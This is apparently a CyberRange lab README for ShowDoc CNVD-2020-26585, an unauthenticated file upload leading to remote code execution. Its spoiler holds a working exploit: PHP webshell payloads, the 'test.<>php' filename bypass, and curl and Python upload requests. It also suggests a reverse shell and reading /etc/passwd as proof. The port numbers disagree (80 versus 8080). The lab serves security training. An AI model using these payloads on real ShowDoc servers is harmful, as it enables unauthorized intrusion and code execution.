# showdoc: CNVD-2020-26585

![hard](https://img.shields.io/badge/difficulty-hard-f85149) ![category](https://img.shields.io/badge/category-showdoc-1f6feb)

# ShowDoc Unauthenticated File Upload and Remote Code Execution (CNVD-2020-26585)

---

## Quick start

```bash
docker compose up -d          # start the lab
docker compose exec toolbox bash   # get your attack shell
```

From your host the target is exposed on:

- <http://localhost:80>  (container port `80`)

From inside the toolbox use the hostname `lab`, e.g. `curl http://lab:80/`.

When you're done:

```bash
docker compose down -v
```

## Objectives

- Understand the unauthenticated file upload vulnerability in ShowDoc versions before 2.8.7
- Exploit the /home/page/uploadImg endpoint to upload a malicious PHP file
- Execute arbitrary PHP code on the server by accessing the uploaded webshell
- Document the root cause and demonstrate the impact of unrestricted file uploads

## Tasks

1. 1. Set up the ShowDoc 2.8.2 lab environment using Docker and verify the application is accessible on port 8080.
2. 2. Enumerate the application to identify the file upload functionality and locate the /home/page/uploadImg endpoint.
3. 3. Craft a multipart/form-data POST request containing a PHP payload with a filename using bypass techniques (e.g., test.<>php).
4. 4. Send the exploit payload and extract the uploaded file path from the server response.
5. 5. Access the uploaded webshell via HTTP and confirm remote code execution (e.g., view phpinfo output or execute system commands).
6. 6. Document the vulnerability chain: missing authentication, insufficient file type validation, and predictable upload directory.

## Success criteria

- PHP file is successfully uploaded to the server without authentication.
- The uploaded file is accessible via HTTP and the PHP code is executed (phpinfo() output or command output visible).
- The full exploit chain is documented with request/response examples.
- The root cause (missing extension validation and lack of authentication) is identified and explained.

## Completing the lab

This is an **open-ended exploitation lab**. There is no specific flag to find -
your goal is to demonstrate successful exploitation as described in the
Success criteria above. Typical proof includes:

- Output of `id` or `whoami` on the target
- Contents of `/etc/passwd` or other sensitive files
- A reverse shell or persistent RCE
- Screenshots/captures of the exploitation chain

## Tools

`curl`, `burpsuite`, `python3`

All of these are preinstalled in the toolbox image unless noted in
[docs/TOOLBOX.md](../../docs/TOOLBOX.md).

## Hints

<details><summary>Hint 1</summary>

Look for file upload functionality in the application — where might users upload documents or images?

</details>

<details><summary>Hint 2</summary>

The vulnerable endpoint is related to image upload. Try to find endpoints that accept file uploads without strict validation.

</details>

<details><summary>Hint 3</summary>

This is an unauthenticated file upload vulnerability. No login is required to exploit it.

</details>

<details><summary>Hint 4</summary>

The upload endpoint is at /index.php?s=/home/page/uploadImg — try uploading a file with a PHP extension.

</details>

<details><summary>Hint 5</summary>

File extension filters may be bypassed using special characters. Try adding <> or other non-standard characters between the filename and extension.

</details>

<details><summary>Hint 6</summary>

Use curl or Burp Suite to craft a multipart/form-data POST request with a malicious PHP payload.

</details>

<details><summary>Hint 7</summary>

Construct a POST request with a PHP webshell filename like 'shell.<>php' and verify the file is saved to a web-accessible directory.

</details>

<details><summary><b>Spoiler:</b> solution approach (click to reveal)</summary>

```
## Overview

ShowDoc is a collaborative documentation platform commonly used by IT teams. Versions prior to 2.8.7 suffer from an unauthenticated file upload vulnerability in the image upload endpoint (/home/page/uploadImg). This endpoint fails to properly validate file types and does not require authentication, allowing attackers to upload arbitrary PHP files and achieve remote code execution (RCE) on the server.

## Exploitation Steps

### Step 1: Verify Lab Environment
Start the vulnerable ShowDoc 2.8.2 environment:
```bash
docker compose up -d
```
Verify the application is running:
```bash
curl http://localhost:8080
```

### Step 2: Craft the Exploit Payload
Create a file named `exploit.txt` containing the malicious PHP code:
```php
<?=phpinfo();?>
```
Alternatively, for command execution:
```php
<?=system($_GET['cmd']);?>
```

### Step 3: Send the Upload Request
Use curl to send a multipart POST request with the PHP payload. The key is using the bypass filename `test.<>php`:
```bash
curl -X POST 'http://localhost:8080/index.php?s=/home/page/uploadImg' \
  -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundary' \
  -F 'editormd-image-file=@exploit.txt;filename=test.<>php'
```

Or use Python for more control:
```python
import requests
files = {'editormd-image-file': ('test.<>php', '<?=phpinfo();?>', 'text/plain')}
response = requests.post('http://localhost:8080/index.php?s=/home/page/uploadImg', files=files)
print(response.text)
```

### Step 4: Access the Uploaded Webshell
The server response will contain the uploaded file path (e.g., `/Public/Uploads/20231215/test.php`). Access it:
```bash
curl http://localhost:8080/Public/Uploads/20231215/test.php
```

For command execution:
```bash
curl 'http://localhost:8080/Public/Uploads/20231215/test.php?cmd=id'
```

### Step 5: Verify RCE
Confirm the PHP code executed by observing phpinfo output or command results. Document the full request and response.

## Root Cause

The vulnerability exists because the `/home/page/uploadImg` endpoint performs insufficient file type validation and lacks authentication checks. The application filters file extensions (e.g., blocking `.php`), but this can be bypassed using special characters like `<>` in the filename, which are stripped during file operations but pass initial validation. The uploaded file is then stored in a web-accessible directory without re-validation.

## Remediation

Upgrade to ShowDoc 2.8.7 or later, which implements proper file type validation using MIME type checking, stores uploads outside the web root, and requires authentication for file operations.
```

</details>

---

<sub>Lab ID: `showdoc-cnvd-2020-26585` · Part of the [CyberRange](https://github.com/) lab collection.</sub>
